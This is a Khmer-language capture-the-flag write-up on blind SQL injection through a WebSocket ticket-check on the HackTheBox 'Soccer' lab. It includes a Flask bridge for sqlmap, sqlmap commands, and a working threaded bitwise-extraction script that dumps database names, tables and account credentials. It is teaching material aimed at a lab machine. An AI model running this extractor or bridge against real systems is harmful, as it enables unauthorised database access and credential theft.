---
title: "Blind SQLi តាម WebSocket"
date: 2026-10-14 13:00:00 +0700
author: YUN Mony
lang: km
categories: [Web]
tags:
  - sqli
  - websocket
  - htb
  - python
  - automation
description: "Blind SQLi តាម WebSocket និងទាញទិន្នន័យឱ្យលឿនដោយប្រើ bitwise extraction។"
cover: /assets/img/cover/ws-sqli.jpg
---

សួស្ដី ថ្ងៃនេះខ្ញុំចែករំលែកអ្វីដែលបានរៀនពីការធ្វើ **SQL Injection (SQLi) តាម WebSocket**។

WebSocket អនុញ្ញាតឱ្យ browser និង server ផ្ញើទិន្នន័យទៅមកក្នុង connection តែមួយ (bi-direction connection)។ User input ក្នុង WebSocket frame ក៏អាចទៅដល់ database query ដូច input ពី HTTP ដែរ។ **បើ app យក input ដែលអ្នកប្រើគ្រប់គ្រងទៅបង្កើត SQL query ដោយមិនប្រើ parameterization វាអាចមាន SQL injection មិនថា input មកតាម protocol ណាទេ។**

ការធ្វើ SQLi តាម WebSocket មានចំណុចពិបាកខ្លះ៖

1. **Tool Not Direct Supported៖** Scanner ដូចជា SQLmap ធ្វើការតាម HTTP request/response។ វាមិនអាចផ្ញើ `ws://` ឬ `wss://` frame ដោយផ្ទាល់ក្នុង workflow ធម្មតារបស់វា។
2. **Blind extraction យឺត៖** បើ response មិនបង្ហាញ error ឬទិន្នន័យផ្ទាល់ យើងត្រូវប្រើ Boolean-based ឬ Time-based blind SQLi។ ជាពិសេស Time-based អាចចំណាយពេលច្រើន។

ក្នុងអត្ថបទនេះ ខ្ញុំប្រើ machine **Soccer** របស់ HackTheBox ដើម្បីបង្ហាញជំហានទាំងមូល៖

1. រក injection point ក្នុង WebSocket message។
2. សរសេរ **HTTP-to-WebSocket bridge** ដោយ Python/Flask ដើម្បីឱ្យ SQLmap សាកបាន។
3. មើលថាហេតុអ្វី Time-based blind extraction យឺត។
4. សរសេរ exploit ផ្ទាល់ខ្លួនដោយប្រើ **SQL-Anding (Bitwise Extraction)** និង threads ដើម្បីទាញ credential ក្នុងរយៈពេលខ្លី។

## គោលគំនិត៖ Bisection និង SQL-Anding

ក្នុង blind SQLi យើងមិនឃើញតម្លៃទិន្នន័យផ្ទាល់ទេ។ យើងសួរ database ជាសំណួរ TRUE/FALSE ដើម្បីទាយ ASCII value របស់ character នីមួយៗ (0–127 សម្រាប់ ASCII ធម្មតា)។

```text
                      Blind SQLi Extraction Strategies

1. Linear Search      Ask: Is it 'a'? Is it 'b'? ... (Up to 95 queries/char) - Very Slow
2. Bisection (Binary) Ask: Is it > 64? Is it > 96? ... (7 queries/char)      - Fast, but Sequential
3. SQL-Anding (Bits)  Ask: Is bit 0 on? Is bit 1 on? ... (7 queries/char)    - Fast & 100% Parallelizable!
```

### 1. Bisection (Binary Search)

SQLmap អាចប្រើ **bisection** ដោយសាកថា ASCII value ធំ ឬតូចជាងចំណុចកណ្ដាល ឧទាហរណ៍ `ASCII(...) > 64`។

- សម្រាប់ character មួយ ត្រូវការយ៉ាងច្រើន **៧ query** ព្រោះ `log2(128) = 7`។
- **ចំណុចកំណត់៖** Query បន្ទាប់អាស្រ័យលើចម្លើយ query មុន។ យើងមិនដឹងថាត្រូវសាក `> 96` ឬ `< 96` ទេ រហូតដល់ទទួលចម្លើយពី `> 64`។ ដូច្នេះត្រូវរង់ចាំ request នីមួយៗតាមលំដាប់។

### 2. SQL-Anding (Bitwise AND)

ASCII value ៧ bit អាចបំបែកជាផលបូកនៃ 1, 2, 4, 8, 16, 32 និង 64៖

```text
ASCII = (bit0 * 1) + (bit1 * 2) + (bit2 * 4) + (bit3 * 8) + (bit4 * 16) + (bit5 * 32) + (bit6 * 64)
```

គិតថា bit ទាំង ៧ ជា **កុងតាក់ ៧** ដែលបើក ឬបិទ៖

- **ឧទាហរណ៍៖ character `-` មាន ASCII value 45**
  - `45 = 32 + 8 + 4 + 1`
  - Bit `1`, `4`, `8` និង `32` **បើក** (`1`)។
  - Bit `2`, `16` និង `64` **បិទ** (`0`)។

យើងសួរ database ៧ សំណួរដោយប្រើ bitwise AND operator `&`៖

1. `ASCII(...) & 1 > 0` → **ពិត** (បូក 1)
2. `ASCII(...) & 2 > 0` → **មិនពិត**
3. `ASCII(...) & 4 > 0` → **ពិត** (បូក 4)
4. `ASCII(...) & 8 > 0` → **ពិត** (បូក 8)
5. `ASCII(...) & 16 > 0` → **មិនពិត**
6. `ASCII(...) & 32 > 0` → **ពិត** (បូក 32)
7. `ASCII(...) & 64 > 0` → **មិនពិត**

បូក bit ដែលពិត៖ `1 + 4 + 8 + 32 = 45` ដែលត្រូវនឹង `'-'`។

### ហេតុអ្វី SQL-Anding អាចលឿនជាង

{% note info %}
**ចំណុចសំខាន់៖** Bit នីមួយៗឯករាជ្យពីគ្នា។ យើងអាចសាក bit ទាំង ៧ និង character នៅទីតាំងផ្សេងៗក្នុងពេលដំណាលគ្នា។

ដូច្នេះអាចផ្ញើ `(7 * length)` query តាម threads ច្រើន ជំនួសការរង់ចាំតាមលំដាប់។
{% endnote %}

_(បើចង់ឃើញការពន្យល់ជារូបភាព អាចមើល [វីដេអូ SQL-Anding](https://www.youtube.com/watch?v=zRBFpCvx1uM)។)_

## Find Injection Point

នៅលើ machine Soccer មានមុខងារពិនិត្យ ticket ដែលប្រើ WebSocket endpoint `ws://soc-player.soccer.htb:9091`។

ពេល browser ពិនិត្យ ticket វាផ្ញើ JSON៖

```json
{ "id": "7782" }
```

បើ ID មិនត្រឹមត្រូវ server ឆ្លើយថា៖

```
Ticket Doesn't Exist
```

![Ticket Doesn't Exist](/assets/img/images/ws-sqli-1.webp)

តែបើខ្ញុំបញ្ចូល SQL boolean expression ដូចជា `1 OR 1=1`៖

```json
{ "id": "1 OR 1=1" }
```

Server ឆ្លើយថា៖

```
Ticket Exists
```

![Ticket Exists](/assets/img/images/ws-sqli-2.webp)

បើសាកលក្ខខណ្ឌមិនពិត `1 OR 1=2` វាឆ្លើយថា `Ticket Doesn't Exist`។

លទ្ធផលនេះបង្ហាញថា៖

1. Input របស់ខ្ញុំអាចប្ដូរលទ្ធផល SQL query នៅ backend។
2. Response ពី WebSocket អាចប្រើជា **Boolean-based blind SQLi oracle**។

## ភ្ជាប់ HTTP ទៅ WebSocket

SQLmap ប្រើ HTTP ដូច្នេះខ្ញុំសរសេរ bridge តូចមួយដោយ Flask។ វាស្ដាប់នៅ `http://127.0.0.1:8000` ទទួល parameter `id` តាម GET បញ្ជូនវាជា WebSocket frame ទៅ target ហើយបម្លែង response ត្រឡប់ជា HTTP response។

```text
+-------------------------+
|   SQLmap / HTTP Client  |
+-------------------------+
       |             ^
   GET |             | HTTP 200 OK
       v             |
+-------------------------+
| Local Flask Middleware  |
|  (127.0.0.1:8000)       |
+-------------------------+
       |             ^
  send |             | recv
       v             |
+-------------------------+
| Target WebSocket Server |
|  (Port 9091)            |
+-------------------------+
       |             ^
 Query |             | Result
       v             |
+-------------------------+
|    Backend Database     |
+-------------------------+
```

### Code របស់ bridge (`ws-middleware.py`)

```python
from flask import Flask, request, Response
from websocket import create_connection
import json

app = Flask(__name__)

WS_URL = 'ws://soc-player.soccer.htb:9091'  # Target WebSocket endpoint

@app.route('/')
def index():
    payload = request.args.get('id', '')

    if not payload:
        return Response("No id parameter", status=400, mimetype='text/plain')

    try:
        ws = create_connection(WS_URL, timeout=10)
        ws.send(json.dumps({"id": payload}))
        raw = ws.recv()
        ws.close()
    except Exception as e:
        # Return a consistent 200 OK so automated tools do not drop the connection
        return Response(f"WS_ERROR: {e}", status=200, mimetype='text/plain')

    # Parse JSON if applicable; fallback to raw text
    try:
        r = json.loads(raw)
    except Exception:
        return Response(raw, status=200, mimetype='text/plain')

    # Preserve both success and error strings for accurate diffing (FOR SQLMAP)
    if r.get('error'):
        body = f"ERROR: {r['error']}"
    else:
        body = f"MESSAGES: {r.get('messages', '')}"

    return Response(body, status=200, mimetype='text/plain')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8000, debug=False)
```

ខ្ញុំសាក bridge ដោយ `curl`៖

```bash
curl "http://127.0.0.1:8000/?id=1"
```

Bridge ទទួល HTTP request ផ្ញើវាតាម WebSocket ហើយផ្ដល់ response ជា plain text។

## សាកជាមួយ SQLmap និងមើល Timing

ពេល bridge ដំណើរការ ខ្ញុំឱ្យ SQLmap សាក local proxy៖

```bash
sqlmap -u "http://127.0.0.1:8000/?id=1" -p id --batch
```

![SQLmap Results](/assets/img/images/ws-sqli-3.webp)

SQLmap រកឃើញចំណុចខ្សោយ។ ក្នុង command នេះ ខ្ញុំកំណត់ **Time-based blind injection** ដោយ `--technique=T`៖

- Time-based blind injection ធ្វើឱ្យ database ផ្អាក (`SLEEP(5)`) ពេលលក្ខខណ្ឌពិត។
- បើប្រើ delay ៥ វិនាទីក្នុងការសាកល្បងមួយ ការទាញទិន្នន័យច្រើន character នឹងយឺត។

### គណនាពេលសម្រាប់ Time-based Extraction

សន្មតថាត្រូវទាញ credential ប្រវែង 127 character៖

- Bisection ត្រូវការប្រហែល ៧ request សម្រាប់ character មួយ។
- បើប្រហែលពាក់កណ្ដាលនៃ query ពិត ហើយនីមួយៗរង់ចាំ ៥ វិនាទី៖

```text
127 chars * 7 requests * 2.5s avg delay ≈ 2,222 seconds (≈ 37 minutes)
```

- បូក network delay និង retry វាអាចចំណាយលើសមួយម៉ោង។

ទោះប្ដូរទៅ Boolean mode (`--technique=B --string="Ticket Exists"`) SQLmap នៅតែត្រូវរង់ចាំ query ដែលអាស្រ័យគ្នាក្នុង bisection។

ដើម្បីកាត់ពេល ខ្ញុំសរសេរ script ប្រើ SQL-Anding។

## Exploit ផ្ទាល់ខ្លួន

Script នេះផ្ញើ bit probe ច្រើនក្នុងពេលដំណាលគ្នាតាម WebSocket ផ្ទាល់ ដោយមិនឆ្លងកាត់ HTTP bridge។

ខ្ញុំប្រើ Boolean-based injection ព្រោះ response បង្ហាញលទ្ធផលភ្លាមៗ។ គោលគំនិត bitwise ដូចគ្នាក៏អាចប្រើជាមួយ Time-based injection បានដែរ តែត្រូវគិតពី delay និង concurrency។

### Exploit script (`exploit.py`)

```python
#!/usr/bin/env python3
import json
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from websocket import create_connection

WS_URL = "ws://soc-player.soccer.htb:9091"
TRUE_STR = "Ticket Exists"
WORKERS = 10


def oracle(probe, retries=2):
    payload = f"1 OR (1=1 AND ({probe}))" # payload place
    for _ in range(retries):
        try:
            ws = create_connection(WS_URL, timeout=10)
            ws.send(json.dumps({"id": payload}))
            resp = ws.recv()
            ws.close()
            if isinstance(resp, bytes):
                resp = resp.decode(errors="replace")
            return TRUE_STR in resp
        except Exception:
            continue
    return False


def dump_number(query, bits=7):
    n = 0
    for p in range(bits):
        if oracle(f"({query}) & {2**p} > 0"):
            n |= 2**p
    return n


def dump_string(query, length):
    val = ""
    for i in range(1, length + 1):
        c = 0
        for p in range(7):
            if oracle(f"ASCII(SUBSTRING(({query}),{i},1)) & {2**p} > 0"):
                c |= 2**p
        val += chr(c)
        print(f"[+] {val}", flush=True)
    return val

# the following function is for multi-threading, so we don't study it here
def dump_string_parallel(query, length):
    result = [0] * (length + 1)

    def probe(pos, bit):
        q = f"ASCII(SUBSTRING(({query}),{pos},1)) & {2**bit} > 0"
        return (pos, bit, oracle(q))


    tasks = [(pos, bit) for pos in range(1, length + 1) for bit in range(7)]

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futures = [ex.submit(probe, p, b) for p, b in tasks]
        done = 0
        total = len(futures)
        for fut in as_completed(futures):
            pos, bit, val = fut.result()
            if val:
                result[pos] |= 2 ** bit
            done += 1
            if done % 7 == 0:
                s = ''.join(chr(result[i]) if result[i] else '' for i in range(1, length + 1))
                print(f"[*] Progress ({done}/{total}) -> {s}", flush=True)

    return ''.join(chr(result[i]) if result[i] else '' for i in range(1, length + 1))


def extract():
    # 1. Database name
    db_len = dump_number("SELECT length(database())")
    print(f"[*] DB Length: {db_len}")
    db = dump_string("SELECT database()", db_len)
    print(f"[+] DB Name: {db}\n")

    # 2. Count tables
    n = dump_number("SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database()", bits=7)
    print(f"[*] Table Count: {n}")

    # 3. Enumerate table names
    for i in range(n):
        length = dump_number(
            f"SELECT LENGTH(table_name) FROM information_schema.tables "
            f"WHERE table_schema=database() ORDER BY table_name LIMIT 1 OFFSET {i}",
            bits=7
        )
        name = dump_string(
            f"SELECT table_name FROM information_schema.tables "
            f"WHERE table_schema=database() ORDER BY table_name LIMIT 1 OFFSET {i}",
            length
        )
        print(f"[+] Table [{i}]: {name}")

    # 4. Dump credentials from accounts table
    print("\n[*] Dumping 'accounts' credentials...")
    l = dump_number("SELECT LENGTH(GROUP_CONCAT(username,0x3a,password)) FROM accounts", bits=8)
    print(f"[*] Creds String Length: {l}")
    creds = dump_string_parallel("SELECT GROUP_CONCAT(username,0x3a,password) FROM accounts", l)
    print(f"[+] Extracted Credentials: {creds}")


if __name__ == "__main__":
    if len(sys.argv) > 2:
        # Manual query mode: python3 exploit.py "SELECT user()" <length>
        query = sys.argv[1]
        length = int(sys.argv[2])
        print(f"[*] Executing custom query: {query} (len={length})")
        print(f"[+] Result: {dump_string_parallel(query, length)}")
    else:
        extract()
```

## របៀប Exploit ដំណើរការ

### ផ្នែកទី 1៖ Oracle Wrapper

```python
def oracle(probe, retries=2):
    payload = f"1 OR (1=1 AND ({probe}))"
```

ហេតុអ្វី payload សរសេរជា `1 OR (1=1 AND (...))`?

- Backend query ពិនិត្យ ID តាម `SELECT ... WHERE id = '<input>'`។
- ខ្ញុំប្រើ `1` ជា ID ដែលមិនមាន ដូច្នេះលក្ខខណ្ឌដំបូងមិនពិត។
- `1 OR (1=1 AND probe)` ធ្វើឱ្យ response អាស្រ័យលើ `probe`៖
  - បើ `probe` **ពិត** → `FALSE OR (TRUE AND TRUE)` → `TRUE` → `Ticket Exists`។
  - បើ `probe` **មិនពិត** → `FALSE OR (TRUE AND FALSE)` → `FALSE` → `Ticket Doesn't Exist`។
- Response ទាំងពីរនេះក្លាយជា oracle សម្រាប់សំណួរពិត/មិនពិត។

### ផ្នែកទី 2៖ ទាញតួលេខ (`dump_number`)

```python
def dump_number(query, bits=7):
    n = 0
    for p in range(bits):
        if oracle(f"({query}) & {2**p} > 0"):
            n |= 2**p
    return n
```

សម្រាប់ប្រវែង ឬចំនួន row ខ្ញុំសាក bit ទី 0 ដល់ 6 សម្រាប់លេខ 0–127។ បើ oracle ឆ្លើយ True ខ្ញុំបើក bit នោះក្នុង `n` ដោយ bitwise OR (`n |= 2**p`)។ ដូច្នេះ ៧ request អាចរកតម្លៃលេខក្នុង range នេះបាន។

### ផ្នែកទី 3៖ ទាញ string ដោយ parallel (`dump_string_parallel`)

```python
tasks = [(pos, bit) for pos in range(1, length + 1) for bit in range(7)]
with ThreadPoolExecutor(max_workers=WORKERS) as ex:
    futures = [ex.submit(probe, p, b) for p, b in tasks]
```

នេះជាចំណុចសំខាន់របស់ SQL-Anding៖

- String ប្រវែង 40 មាន `40 * 7 = 280` bit ត្រូវសាក។
- ខ្ញុំបង្កើត task ទាំង 280 រួចចែកទៅ worker threads 10។ Bit នីមួយៗមិនចាំបាច់រង់ចាំ bit ផ្សេងទេ។
- ពេល task មួយចប់ វាបញ្ចូល bit នោះទៅទីតាំងត្រូវគ្នាក្នុង `result` ដោយ `result[pos] |= 2 ** bit`។

### ផ្នែកទី 4៖ ទាញ Schema ឱ្យមានប្រសិទ្ធភាព

ខ្ញុំភ្ជាប់ row ជា string មួយ មុនទាញចេញ៖

```sql
SELECT GROUP_CONCAT(username, 0x3a, password) FROM accounts
```

- `0x3a` ជា hexadecimal របស់ `:` ដែលប្រើបំបែក username និង password។
- វាភ្ជាប់ credential ទាំងអស់ជា string ដូចជា `admin:Pass123,player:PlayerPass`។ ខ្ញុំអាចទាញទិន្នន័យទាំងមូលក្នុងការដំណើរការ parallel មួយ។

## ដំណើរការ និងលទ្ធផល

ខ្ញុំដំណើរការ exploit ដែលប្រើ threads លើ target៖

![Exploit Results](/assets/img/images/ws-sqli-4.webp)

ការទាញ credential ទាំងមូលចប់ក្នុង **37.28 វិនាទី**។

តារាងនេះប្រៀបធៀបពេលវេលាប៉ាន់ស្មានសម្រាប់ 127 character៖

| វិធី | Technique | របៀបដំណើរការ | ពេលប៉ាន់ស្មានសម្រាប់ 127 character |
| :---------------- | :----------------------- | :------------------------------ | :---------------------- |
| **SQLmap** | Time-based Blind | តាមលំដាប់ (1 thread) | ~35–60+ នាទី |
| **SQLmap** | Boolean-based Blind | តាមលំដាប់ (1 thread) | ~2–4 នាទី |
| **Script ផ្ទាល់ខ្លួន** | **SQL-Anding (Bitwise)** | **Parallel (10 workers)** | **~30–40 វិនាទី** |

បើអ្នកអានមកដល់ចុងនេះ ខ្ញុំសង្ឃឹមថាអត្ថបទនេះមានប្រយោជន៍ :D

អរគុណដែលអាន។ 

_— Mony_
